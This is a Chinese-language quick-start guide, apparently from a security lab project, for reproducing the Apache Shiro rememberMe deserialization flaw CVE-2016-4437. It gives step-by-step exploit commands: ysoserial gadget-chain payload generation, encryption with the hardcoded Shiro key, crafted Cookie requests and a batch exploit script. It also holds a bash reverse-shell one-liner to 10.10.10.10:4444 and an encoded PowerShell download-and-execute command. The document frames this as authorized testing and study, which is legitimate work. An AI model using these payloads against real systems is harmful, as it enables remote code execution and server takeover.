# CVE-2016-4437 快速开始指南

## ⚡ 5 分钟漏洞复现指南

### 0. 环境依赖说明

本项目已配置 **Commons-Collections 3.2.1**，支持以下反序列化链：
- ✅ **CC6** (CommonsCollections6) - **最稳定，推荐★**
- ✅ **CC1** (CommonsCollections1) - JDK 7u21 之前
- ✅ **CC3** (CommonsCollections3) - JDK 8u71 之前
- ✅ **CB1** (CommonsBeanutils1) - 备选方案

---

## 🚀 最快方式：使用 gen_payload.py（推荐）

### 1️⃣ 一键生成

```bash
# 进入项目目录
cd F:\Tools\codexwork\shiro

# 安装依赖（首次）
pip install pycryptodome

# 下载 YSOSerial（如果还没有）
# https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar

# 生成 payload（最简单方式）
python gen_payload.py
```

**输出示例：**
```
======================================================================
[+] 生成的 Cookie (复制到 Burp):
======================================================================
rememberMe=fHgyKJW1bUx9QFYMLuVgZ9MVIQEXExPRrzJYVHzEJJpqq6e/crql...
======================================================================
[+] 已保存到: payload_CommonsCollections6_calc.txt
```

### 2️⃣ 复制到 Burp

```http
GET / HTTP/1.1
Host: localhost:8080
Cookie: rememberMe=fHgyKJW1bUx9QFYMLuVgZ9MVIQEXExPRrzJYVHzEJJpqq6e/crql...
```

发送 → **计算器弹出！** 🎉

---

## 📋 gen_payload.py 完整用法

### 基本用法

```bash
# 默认 CC6 + calc.exe
python gen_payload.py

# 指定命令
python gen_payload.py whoami
python gen_payload.py notepad
python gen_payload.py "cmd /c dir"
```

### 指定 Gadget 链

```bash
# ⭐ CommonsCollections6（最稳定，推荐）- 默认
python gen_payload.py CC6 calc

# CommonsCollections1（JDK 7u21 之前）
python gen_payload.py CC1 calc

# CommonsCollections3（JDK 8u71 之前）
python gen_payload.py CC3 whoami

# CommonsBeanutils1（备选）
python gen_payload.py CB1 "whoami"
```

### Linux 反弹 Shell

```bash
python gen_payload.py CC6 "bash -c 'exec bash -i &>/dev/tcp/10.10.10.10/4444 <&1'"
```

### Windows 高级命令

```bash
# 创建文件
python gen_payload.py CC6 "cmd /c echo pwned > C:\\Windows\\Temp\\pwned.txt"

# 下载执行
python gen_payload.py CC6 "powershell -enc SABlAGwAbABvAA=="
```

---

## 🐍 传统方式（手动生成）

如果不使用 gen_payload.py：

### 1️⃣ 生成 Payload

```bash
# 使用 YSOSerial 生成
java -jar ysoserial-all.jar CommonsCollections6 "calc.exe" > payload.bin
```

### 2️⃣ 加密

```bash
python encrypt_shiro.py payload.bin
```

### 3️⃣ 发送

```bash
curl http://localhost:8080/ -H "Cookie: rememberMe=<生成的值>"
```

---

## 🔧 环境准备

### 安装 Python 依赖

```bash
pip install pycryptodome
```

### 下载 YSOSerial

```bash
# Windows PowerShell
wget https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar -O ysoserial-all.jar

# 或浏览器直接下载
```

### 启动服务

```bash
# 编译
mvn clean package -DskipTests

# 运行
java -jar target/shiro-demo-0.0.1-SNAPSHOT.jar
```

---

## 🎯 推荐链选择

| 场景 | 推荐链 | 原因 |
|------|--------|------|
| **通用测试** | **CC6** | 最稳定，无视 JDK 版本 |
| JDK 7 目标 | CC1 | 经典链 |
| JDK 8 早期 | CC3 | 绕过 Annotation 修复 |
| CC 不可用 | CB1 | CommonsBeanutils 方案 |

**无脑选 CC6，99% 场景都能用！**

---

## 🐛 常见问题

### Q: 返回 rememberMe=deleteMe？

**原因：** 密钥不匹配或配置错误

**解决：**
```bash
# 1. 停止服务
# 2. 重新编译
mvn clean package -DskipTests

# 3. 重新运行
java -jar target/shiro-demo-0.0.1-SNAPSHOT.jar

# 4. 用 gen_payload.py 重新生成
python gen_payload.py CC6 calc
```

### Q: CC1 不弹计算器？

**原因：** JDK 版本太高（8u71+），CC1 被修复

**解决：** 改用 **CC6**
```bash
python gen_payload.py CC6 calc
```

### Q: 如何验证服务版本？

访问 http://localhost:8080/ 确认显示：
```
Shiro 版本：1.2.4 (存在漏洞)
硬编码密钥：kPH+bIxk5D2deZiIxcaaaA==
```

---

## 📌 完整 Curl 命令

保存为 `exploit.bat`：

```batch
@echo off
cd F:\Tools\codexwork\shiro

:: 生成 payload
python gen_payload.py CC6 calc > cookie.txt

:: 提取 Cookie
for /f "tokens=2" %%a in ('findstr "rememberMe=" cookie.txt') do set COOKIE=%%a

:: 发送请求
curl http://localhost:8080/ -H "Cookie: rememberMe=%COOKIE%"

echo.
echo 查看是否弹出计算器！
pause
```

---

## 🎓 学习建议

1. **先用 gen_payload.py 测试** → 验证环境正常
2. **理解加密过程** → 阅读 `encrypt_shiro.py`
3. **尝试不同链** → CC1/CC3/CC6 对比测试
4. **抓包分析** → 用 Wireshark 观察 Cookie 传输

---

## ⚖️ 法律声明

本环境仅用于授权的安全测试和学习研究，严禁用于非法用途！
